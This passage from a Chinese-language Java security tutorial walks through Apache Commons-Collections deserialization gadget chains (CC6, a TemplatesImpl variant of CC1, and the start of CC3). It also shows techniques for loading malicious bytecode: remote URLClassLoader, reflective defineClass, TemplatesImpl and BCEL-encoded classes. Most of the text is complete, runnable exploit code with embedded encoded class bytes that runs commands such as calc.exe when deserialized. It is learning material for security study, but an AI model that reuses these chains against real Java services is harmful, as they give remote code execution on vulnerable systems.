outerMap.remove(“keykey”)
```

完整的代码：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;

public class CC6 {
    public static void main(String[] args) throws Exception {
        Transformer[] fakeTransformers = new Transformer[]{new
                ConstantTransformer(1)};
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{
                        String.class,
                        Class[].class}, new Object[]{"getRuntime",
                        new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{
                        Object.class,
                        Object[].class}, new Object[]{null, new
                        Object[0]}),
                new InvokerTransformer("exec", new Class[]{String.class
                },
                        new String[]{"calc.exe"}),
                new ConstantTransformer(1),
        };
        Transformer transformerChain = new ChainedTransformer(fakeTransformers);
        // 不再使用原CommonsCollections6中的HashSet，直接使用HashMap
        Map innerMap = new HashMap();
        Map outerMap = LazyMap.decorate(innerMap, transformerChain);
        TiedMapEntry tme = new TiedMapEntry(outerMap, "keykey");
        Map expMap = new HashMap();
        expMap.put(tme, "valuevalue");
        outerMap.remove("keykey");
        Field f = ChainedTransformer.class.getDeclaredField("iTransformers");
        f.setAccessible(true);
        f.set(transformerChain, transformers);
        // ==================
        // 生成序列化字符串
        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(expMap);
        oos.close();
        // 本地测试触发
        System.out.println(barr);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(barr.toByteArray()));
        Object o = (Object) ois.readObject();
    }
}
```

![](./images/55.webp)

现在对着最初的Gadget，我们来回忆一下整个过程，通过 `TiedMapEntry tme = new TiedMapEntry(outerMap, "keykey")`以及后面对于恶意transformer的替换，我们实现了对`TiedMapEntry`使用恶意transformer实例化，只要触发他的`TiedMapEntry#get`即可触发恶意代码。为了触发 `TiedMapEntry#get` ，我们需要触发 `TiedMapEntry#getValue()`；而为了触发 `TiedMapEntry#getValue()，` 我们需要需要触发`TiedMapEntry#hashCode()`；为了触发`TiedMapEntry#hashCode`，我们想到了最初URLDNS链子里的HashMap，因为`HashMap#readobject`里触发了`HashMap#hash()`，而`HashMap#hash()`可以触发`key.hashCode()`，所以我们需要使用`Map expMap = new HashMap(); expMap.put(tme, "valuevalue")`，将已经装好恶意 Map 的 `TiedMapEntry` 对象 tme 作为 `expMap` 的 key ，因为这样在HashMap readobject的时候就可以触发`HashMap#hash()`从而触发`key.hashCode()`即`TiedMapEntry#hashCode()`，然后一路执行直到我们最后的恶意代码。

# Java中动态加载字节码

## Java字节码

Java 里的字节码是 Java 程序编译后生成的一种中间表示形式，它不是纯机器码，也不是源代码，而是介于两者之间的 “可移植的指令集”，这就要说到一个有趣的点，因为 Java 程序的执行其实不直接依赖具体操作系统或硬件架构，而是由 JVM（Java Virtual Machine，Java虚拟机）来负责解释执行或编译为本地机器码。

JVM是Java为了实现跨平台而引入的，Java的核心设计理念叫做：Write Once, Run Anywhere（一次编写，到处运行），所以 Java 把源代码编译成中间格式 —— 字节码（.class 文件），这个中间格式不会直接运行在操作系统上，而是运行在各平台提供的 JVM 上。因此我们在命令行里看到的程序输出，其实是JVM执行之后输出的，而不是真的由我们的操作系统执行的结果，你甚至可以使用kotlin等等非java的语言编写程序，只要你的编译器能将其编译成.class文件，他们都可以在JVM上运行。

因此这里我们所说的字节码非常广义，只要他是能被恢复成类并在JVM里执行的字节序列，我们都认为他是一种Java字节码。

## URLClassLoader远程加载

`ClassLoader`的作用是在运行时把 `.class` 字节码文件加载进 JVM，并生成对应的 `Class` 对象。我们写的每个类在运行前都必须被加载进 JVM，而这个加载的过程就是由类加载器 `ClassLoader` 来完成的。默认情况下，`ClassLoader` 根据类名加载类，这个类是一个完整的路径，比如`java.lang.runtime`。

而 `URLClassLoader` 就是 Java 提供的一个非常常用的类加载器，它可以通过 URL 来动态加载类或 jar 包里的类，它是 `java.net.URLClassLoader` 类，是 `ClassLoader` 的一个子类，可以：

- 常用于插件系统、动态扩展模块等
- 从本地路径、网络路径、jar 包中加载类
- 用指定的 `URL[]` 作为 classpath

正常情况下，Java会根据配置项 sun.boot.class.path 和 java.class.path 中列举到的基础路径（这些路径是经过处理后的 java.net.URL 类）来寻找.class文件来加载，而这个基础路径有分为三种情况：

- URL未以斜杠 / 结尾，则认为是一个JAR文件，使用 JarLoader 来寻找类，即为在Jar包中寻找.class文件
- URL以斜杠 / 结尾，且协议名是 file ，则使用 FileLoader 来寻找类，即为在本地文件系统中寻 找.class文件
- URL以斜杠 / 结尾，且协议名不是 file ，则使用最基础的 Loader 来寻找类

一般而言，我们开发的时候都是用的前两者，而如果出现非file协议的情况，比如http协议，我们就会使用Loader来寻找类。

比如我们现在写一个Evil.java：

```
package classExample;

public class Evil {
    public static void main(String[] args) {
        try {
            Runtime.getRuntime().exec("calc.exe");
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

然后本地进行编译，或者直接用idea Run一次，应该能看到编译生成好的class文件：

![](./images/56.webp)

我们直接在这个目录用python快速启动一个web服务：

```
python -m http.server 8000
```

接着写一个受害者端加载远程恶意类的代码：

```
package classExample;

import java.lang.reflect.Method;
import java.net.URL;
import java.net.URLClassLoader;

public class RemoteLoader {
    public static void main(String[] args) throws Exception {
        // 攻击者的HTTP地址
        URL url = new URL("http://127.0.0.1:8000/");
        URLClassLoader classLoader = new URLClassLoader(new URL[]{url});

        // 加载类
        Class<?> clazz = classLoader.loadClass("classExample.Evil");

        // 调用 main 方法（或构造方法）
        Method mainMethod = clazz.getMethod("main", String[].class);
        mainMethod.invoke(null, (Object) new String[]{});
    }
}
```

![](./images/57.webp)

有点像早年的php远程文件包含，不过这种远程类加载在 JDK 8 及之前默认允许，JDK 11+ 默认对远程类加载限制更严格，就没这么好使了。

## defineClass直接加载

加载字节码，无论是远程还是本地，最后都会到defineClass，Java会经过三个方法调用：ClassLoader#loadClass=>ClassLoader#findClass=>ClassLoader#defineClass

- loadClass 的作用是从已加载的类缓存、父加载器等位置寻找类（这里实际上是双亲委派机制），在前面没有找到的情况下，执行 findClass
- findClass 的作用是根据基础URL指定的方式来加载类的字节码，就像上一节中说到的，可能会在本地文件系统、jar包或远程http服务器上读取字节码，然后交给 defineClass
- defineClass 的作用是处理前面传入的字节码，将其处理成真正的Java类

defineClass决定了如何将一段字节流转化成Java类，而默认情况下，他是一个native对象，逻辑在JVM的C语言代码中。不过defineClass调用的时候，类对象不会被初始化，所以如果要使用defineClass来加载类的时候，需要想办法调用构造方法，而 ClassLoader#defineClass 是一个保护属性，要想访问它，只能通过我们的老朋友——反射：

```
package classExample;

import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.util.Base64;

public class defineClass {
    public static void main(String[] args) throws NoSuchMethodException, InvocationTargetException, IllegalAccessException, InstantiationException {
        Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", String.class, byte[].class, int.class, int.class);
        defineClass.setAccessible(true);

        byte[] code = Base64.getDecoder().decode("yv66vgAAADQAGwoABgANCQAOAA8IABAKABEAEgcAEwcAFAEABjxpbml0PgEAAygpVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBAApTb3VyY2VGaWxlAQAKSGVsbG8uamF2YQwABwAIBwAVDAAWABcBAAtIZWxsbyBXb3JsZAcAGAwAGQAaAQAFSGVsbG8BABBqYXZhL2xhbmcvT2JqZWN0AQAQamF2YS9sYW5nL1N5c3RlbQEAA291dAEAFUxqYXZhL2lvL1ByaW50U3RyZWFtOwEAE2phdmEvaW8vUHJpbnRTdHJlYW0BAAdwcmludGxuAQAVKExqYXZhL2xhbmcvU3RyaW5nOylWACEABQAGAAAAAAABAAEABwAIAAEACQAAAC0AAgABAAAADSq3AAGyAAISA7YABLEAAAABAAoAAAAOAAMAAAACAAQABAAMAAUAAQALAAAAAgAM");
        Class hello = (Class) defineClass.invoke(ClassLoader.getSystemClassLoader(), "Hello", code, 0, code.length);
        hello.newInstance();

    }
}
```

![](./images/58.webp)

## TemplatesImpl加载字节码

defineClass过于底层，一般的开发者也用不到它，不过Java的一些类还是用到了它，那就是TemplatesImpl， 我们搜一下 TemplatesImpl，可以看到它定义了一个 TransletClassLoader，而它重写了defineClass：

![](./images/59.webp)

它没有声明定义域，所以从父类的 protected 变成了现在的 default，可以被实现了该接口的类或其子类的对象调用，我们回溯一下调用链，首先可以看到一个`TemplatesImpl#defineTransletClasses()`，可惜是private的：

![](./images/60.webp)

再往回跟，可以看到 getTransletInstance 调用了 defineTransletClasses ，可惜还是一个private的：

![](./images/61.webp)

最后，我们可以看到一个public的newTransFormer的调用了 getTransletInstance，这玩意儿就能在外面被调用了 ：

![](./images/62.webp)

整合一下，现在的链子就是：

```
TemplatesImpl#newTransformer() -> TemplatesImpl#getTransletInstance() ->
TemplatesImpl#defineTransletClasses()-> TransletClassLoader#defineClass()
```

那怎么构造poc呢，我们往回看看怎么传入我们的数据，首先defineClass只需要把code传进去就行了，这没什么好说的，而回到 `defineTransletClasses` 这里，涉及到了 `TransletClassLoader` 对象的创建，因此第二个参数必须传入否则会报错，我们传个null就行：

![](./images/63.webp)

所以我们得写个：

```
setFieldValue(templates,"_tfactory",new TransformerFactoryImpl());
```

从图里可以看到 `defineClass` 执行的代码来自于 `_bytecodes`，而这是一个可控的私有成员变量：

![](./images/64.webp)

所以我们的代码得是：

```
setFieldValue(templates,"_bytecodes",new byte[][]{bytes});
```

再往回跟可以看到 `getTransletInstance` 这里还必须满足_name不为null，否则直接return null了就不走下面的 `defineTransletClasses` 了：

![](./images/65.webp)

所以我们得给_name随便设个值保证他不为空：

```
setFieldValue(templates,"_name","test");
```

不过我们现在想直接跑我们的序列化数据其实是跑不通的，因为 `TemplatesImpl` 加载的字节码对应的类必须是 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet` 的子类，所以我们需要构造一个继承了 `AbstractTranslet` 的类，在他的构造方法里去写我们要执行的代码：

```
package classExample;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

public class TempClass extends AbstractTranslet {
    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }

    public TempClass() {
        super();
        System.out.println("Hello Fushuling");
    }
}
```

然后用javac TempClass.java把它编译成TempClass.class，最后写个代码把它转成base64：

```
package classExample;

import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Base64;

public class BytecodeToBase64 {
    public static void main(String[] args) throws Exception {
        // 读取字节码文件
        Path path = Paths.get("C:\\Users\\24254\\Desktop\\java笔记\\java-top-speed\\src\\classExample\\TempClass.class");
        byte[] bytecode = Files.readAllBytes(path);

        // 将字节码转换为Base64格式字符串
        String base64 = Base64.getEncoder().encodeToString(bytecode);

        // 输出Base64格式字符串
        System.out.println(base64);
    }
}
```

用这个获得的base64填充我们的字节码数据，最后的代码：

```
package classExample;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;

import java.lang.reflect.Field;
import java.util.Base64;

public class TemplatesImplTest {
    public static void main(String[] args) throws Exception {
        byte[] bytes = Base64.getDecoder().decode("yv66vgAAADQALAoABgAdCQAeAB8IACAKACEAIgcAIwcAJAEACXRyYW5zZm9ybQEAcihMY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTtbTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBABJMb2NhbFZhcmlhYmxlVGFibGUBAAR0aGlzAQAYTGNsYXNzRXhhbXBsZS9UZW1wQ2xhc3M7AQAIZG9jdW1lbnQBAC1MY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTsBAAhoYW5kbGVycwEAQltMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOwEACkV4Y2VwdGlvbnMHACUBAKYoTGNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9ET007TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvZHRtL0RUTUF4aXNJdGVyYXRvcjtMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOylWAQAIaXRlcmF0b3IBADVMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9kdG0vRFRNQXhpc0l0ZXJhdG9yOwEAB2hhbmRsZXIBAEFMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOwEABjxpbml0PgEAAygpVgEAClNvdXJjZUZpbGUBAA5UZW1wQ2xhc3MuamF2YQwAGQAaBwAmDAAnACgBABNIZWxsbyBUZW1wbGF0ZXNJbXBsBwApDAAqACsBABZjbGFzc0V4YW1wbGUvVGVtcENsYXNzAQBAY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL3J1bnRpbWUvQWJzdHJhY3RUcmFuc2xldAEAOWNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9UcmFuc2xldEV4Y2VwdGlvbgEAEGphdmEvbGFuZy9TeXN0ZW0BAANvdXQBABVMamF2YS9pby9QcmludFN0cmVhbTsBABNqYXZhL2lvL1ByaW50U3RyZWFtAQAHcHJpbnRsbgEAFShMamF2YS9sYW5nL1N0cmluZzspVgAhAAUABgAAAAAAAwABAAcACAACAAkAAAA/AAAAAwAAAAGxAAAAAgAKAAAABgABAAAADQALAAAAIAADAAAAAQAMAA0AAAAAAAEADgAPAAEAAAABABAAEQACABIAAAAEAAEAEwABAAcAFAACAAkAAABJAAAABAAAAAGxAAAAAgAKAAAABgABAAAAEgALAAAAKgAEAAAAAQAMAA0AAAAAAAEADgAPAAEAAAABABUAFgACAAAAAQAXABgAAwASAAAABAABABMAAQAZABoAAQAJAAAAPwACAAEAAAANKrcAAbIAAhIDtgAEsQAAAAIACgAAAA4AAwAAABUABAAWAAwAFwALAAAADAABAAAADQAMAA0AAAABABsAAAACABw=");
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][]{bytes});
        setFieldValue(templates, "_name", "test");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());
        templates.newTransformer();
    }

    //利用反射给私有变量赋值如下
    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }
}
```

![](./images/66.webp)

## 利用BCEL ClassLoader加载字节码

**BCEL（Byte Code Engineering Library）** 是 Apache 提供的一个强大的开源库，用于分析、创建和修改 Java 字节码（.class 文件），不需要源代码就能操作 Java 类文件。

BCEL 可以被看作是一个“Java 字节码编辑器”，它允许你在运行前或运行时：

- 读取 `.class` 文件
- 修改其中的方法、字段、字节码指令
- 甚至动态生成新的类

常被用于字节码注入/插桩、静态分析等等，BCEL 提供了几个核心类：

- `InstructionFactory`: 快速创建各种字节码指令。
- `ClassParser`: 读取 `.class` 文件并生成 `JavaClass` 对象。
- `JavaClass`: 表示一个类，包含方法、字段等信息。
- `MethodGen`: 用于构造或修改方法。
- `InstructionList`: 管理一个方法体里的字节码指令集合。

比如就拿上一节里我们编译出来的Temp.class为例，我们可以使用 BCEL 直接读取这个class，获取他的类名：

```
package classExample;

import com.sun.org.apache.bcel.internal.classfile.ClassParser;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;

public class ReadClass {
    public static void main(String[] args) throws Exception {
        ClassParser parser = new ClassParser("C:\\Users\\24254\\Desktop\\java笔记\\java-top-speed\\src\\classExample\\TempClass.class");
        JavaClass clazz = parser.parse();
        System.out.println("类名: " + clazz.getClassName());
        clazz.getMethods(); // 可以进一步遍历方法、字段等
    }
}
```

![](./images/67.webp)

这里我们可以使用BCEL 提供的 Repository 将一个Java Class 先转换成原生字节码，或者直接使用javac命令来编译java文件生成字节码，然后使用 Utility 用于将原生的字节码转换成BCEL格式的字节码，首先创建一个恶意类：

```
package classExample;

public class Evil {
    public void exec() {
        try {
            Runtime.getRuntime().exec("calc.exe");
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

用javac Evil.java编译成Evil.class，然后我们将原生的字节码转换成BCEL格式的字节码：

```
package classExample;

import com.sun.org.apache.bcel.internal.Repository;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.bcel.internal.classfile.Utility;

public class HelloBCEL {

    public static void main(String[] args) throws Exception {
        encode();
    }

    protected static void encode() throws Exception {
        JavaClass cls = Repository.lookupClass(classExample.Evil.class);
        String code = Utility.encode(cls.getBytes(), true);
        System.out.println("== BCEL 编码字节码 ==");
        System.out.println("$$BCEL$$" + code);  // 加上前缀才能被识别
    }
}
```

![](./images/68.webp)

接着用 BCEL ClassLoader 加载这串字节码然后执行其中的代码：

```
package classExample;

import com.sun.org.apache.bcel.internal.Repository;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.bcel.internal.classfile.Utility;

public class HelloBCEL {

    public static void main(String[] args) throws Exception {
        //encode();
        decode();
    }

    protected static void encode() throws Exception {
        JavaClass cls = Repository.lookupClass(classExample.Evil.class);
        String code = Utility.encode(cls.getBytes(), true);
        System.out.println("== BCEL 编码字节码 ==");
        System.out.println("$$BCEL$$" + code);  // 加上前缀才能被识别
    }

    protected static void decode() throws Exception {
        // 将 encode() 打印出来的 BCEL 字符串粘贴到这里
        String bcelStr = "$$BCEL$$$l$8b$I$A$A$A$A$A$A$AmQMo$d3$40$Q$7d$eb8$b1c$i$d2$ba$a4$7c$7f$b6$88$U$a4$e6$c2$ad$88$L$K$t$f3$nR$95$f3fY$85m$j$3b$b27U$fe$R$e7$5e$K$e2$c0$P$e0G$n$de$$U$5b$a9X$f2$3c$cf$9b7of$e4$df$7f$7e$fe$C$f0$SO$T$c4$b8$99$e0$Wn$c7$b8$e3$f0n$84$7b$J$da$b8$l$e1A$84$87$C$9dW$a64$f6$b5$40k$b8s$m$Q$be$a9$beh$81$7enJ$fd$7e9$9f$eaz_N$L2Y$5e$vY$i$c8$da$b8$fc$8c$M$edW$d3$Il$e4$aa$90M3$5e$c9$f9$a2$d0$a3$f1$b1$v$f6X$d4$x$ad$E$Eu$83$fcP$k$cbQ$n$cb$d9h$bcRzaMUR$d2$9bX$a9$8e$de$c9$85$f7$e3j$C$c9$a4Z$d6J$bf5$ce$bf$eb$acv$5do$8a$$$92$I$8fR$3c$c6$T$81$98$bb$a8$5d$OH$b1$86$zn$f0$l$ff$U$dbH$E$d6$af$ec$s$b0v$n$ff0$3d$d4$caRvA$7dZ$96$d6$cc9$3e$99i$7b$9e$M$86$3b$f9$V$Nox6$bcDOlm$ca$d9$dee$e5$c7$baR$bai$a8$ec$_X$b4$fe$e4$fdZ$w$cdS$o$fe$l$f7$E$Q$ee$40$c6k$ccFDAl$3f$ff$Oq$e2$cb$vc$c7$93$z$f4$Y$d3$7f$C$5cG$9f$c8$8b$ce$9b$8f$a8$O$88$d9$P$EY$eb$U$e1$e7o$88$f3$X$a7$e8$9c$f8$9e$$$7b$dbtq$8e$9b$fcr$be$5d$cfFt$8e$b1N$a7$9e$af$F$c4$90y$e6$fb$b2$b3Y$h$7c$p$Ey$84$h$n$L$D$bf$de$e6_$e0$8bW$84s$C$A$A";
        com.sun.org.apache.bcel.internal.util.ClassLoader loader =
                new com.sun.org.apache.bcel.internal.util.ClassLoader();

        Class<?> clazz = loader.loadClass(bcelStr);
        Object instance = clazz.getDeclaredConstructor().newInstance();
        clazz.getMethod("exec").invoke(instance);
    }
}
```

![](./images/69.webp)

可惜在Java 8u251的更新中，这个ClassLoader被移除了，所以高版本也用不了了，令人感叹。

# CommonsCollections3

CC3的出现，是为了绕过⼀些规则对InvokerTransformer的限制，比如最初的demo里我们就用了这个InvokerTransformer：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.util.HashMap;
import java.util.Map;

public class easycc1 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.getRuntime()),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc.exe"}),
        };
        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();
        Map outerMap = TransformedMap.decorate(innerMap, null, transformerChain);
        outerMap.put("test", "xxxx");
    }
}
```

而在上一节中，我们学习了如何利⽤ TemplatesImpl 执⾏字节码，回忆一下它的利用链：

```
TemplatesImpl#newTransformer() => TemplatesImpl#getTransletInstance() =>
TemplatesImpl#defineTransletClasses() => TransletClassLoader#defineClass()
```

所以自然而然，我们就能想到用 TemplatesImpl 接上CC1的链子，只需要CC1和 TemplatesImpl 的这两段POC，即可很容易地改造出⼀个执⾏任意字节码的CommonsCollections利⽤链，我们只需要将最初demo中 InvokerTransformer 执⾏的⽅法改成 TemplatesImpl#newTransformer ，即为：

```
Transformer[] transformers = new Transformer[]{
 new ConstantTransformer(obj),
 new InvokerTransformer("newTransformer", null, null)
};
```

这里我就直接用之前的字节码数据了，整合一下代码如下：

```
package classExample;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class NewCC1 {
    //利用反射给私有变量赋值如下
    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void main(String[] args) throws Exception {
        byte[] bytes = Base64.getDecoder().decode("yv66vgAAADQALAoABgAdCQAeAB8IACAKACEAIgcAIwcAJAEACXRyYW5zZm9ybQEAcihMY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTtbTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBABJMb2NhbFZhcmlhYmxlVGFibGUBAAR0aGlzAQAYTGNsYXNzRXhhbXBsZS9UZW1wQ2xhc3M7AQAIZG9jdW1lbnQBAC1MY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTsBAAhoYW5kbGVycwEAQltMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOwEACkV4Y2VwdGlvbnMHACUBAKYoTGNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9ET007TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvZHRtL0RUTUF4aXNJdGVyYXRvcjtMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOylWAQAIaXRlcmF0b3IBADVMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9kdG0vRFRNQXhpc0l0ZXJhdG9yOwEAB2hhbmRsZXIBAEFMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOwEABjxpbml0PgEAAygpVgEAClNvdXJjZUZpbGUBAA5UZW1wQ2xhc3MuamF2YQwAGQAaBwAmDAAnACgBABNIZWxsbyBUZW1wbGF0ZXNJbXBsBwApDAAqACsBABZjbGFzc0V4YW1wbGUvVGVtcENsYXNzAQBAY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL3J1bnRpbWUvQWJzdHJhY3RUcmFuc2xldAEAOWNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9UcmFuc2xldEV4Y2VwdGlvbgEAEGphdmEvbGFuZy9TeXN0ZW0BAANvdXQBABVMamF2YS9pby9QcmludFN0cmVhbTsBABNqYXZhL2lvL1ByaW50U3RyZWFtAQAHcHJpbnRsbgEAFShMamF2YS9sYW5nL1N0cmluZzspVgAhAAUABgAAAAAAAwABAAcACAACAAkAAAA/AAAAAwAAAAGxAAAAAgAKAAAABgABAAAADQALAAAAIAADAAAAAQAMAA0AAAAAAAEADgAPAAEAAAABABAAEQACABIAAAAEAAEAEwABAAcAFAACAAkAAABJAAAABAAAAAGxAAAAAgAKAAAABgABAAAAEgALAAAAKgAEAAAAAQAMAA0AAAAAAAEADgAPAAEAAAABABUAFgACAAAAAQAXABgAAwASAAAABAABABMAAQAZABoAAQAJAAAAPwACAAEAAAANKrcAAbIAAhIDtgAEsQAAAAIACgAAAA4AAwAAABUABAAWAAwAFwALAAAADAABAAAADQAMAA0AAAABABsAAAACABw=");
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][]{bytes});
        setFieldValue(templates, "_name", "test");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(templates),
                new InvokerTransformer("newTransformer", null, null),
        };
        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();
        Map outerMap = TransformedMap.decorate(innerMap, null, transformerChain);
        outerMap.put("test", "xxxx");
    }

}
```

![](./images/70.webp)

经过对于CC1+TemplatesImpl的介绍，我们现在来看看CC3是怎么个事儿，在ysoserial的CC3中，可以发现他用了两个新的东西，一个叫`TrAXFilter`，一个叫`InstantiateTransformer`。

先来看看TrAXFilter，可以看到它的构造方法里竟然直接调用了TemplatesImpl链子的入口点newTransformer：

![](./images/71.webp)

接着我们去找一个地方触发 TrAXFilter 的构造方法，可以看到 InstantiateTransformer 完美的解决了这个问题，它的作用就是调用构造方法：

![](./images/72.webp)

现在思路就很明显了，利用 InstantiateTransformer 调用 TrAXFilter 的构造方法，再利用 TrAXFilter 触发 TemplatesImpl 链子的入口点 newTransformer，这样就又能在不使用 InvokerTransformer 的情况下触发CC链了，其他的其实和CC1都一样，只是需要我们修改一下ChainedTransformer，完整代码如下：

```
package classExample;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.map.LazyMap;

import javax.xml.transform.Templates;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Retention;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class CC3 {
    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void main(String[] args) throws Exception {
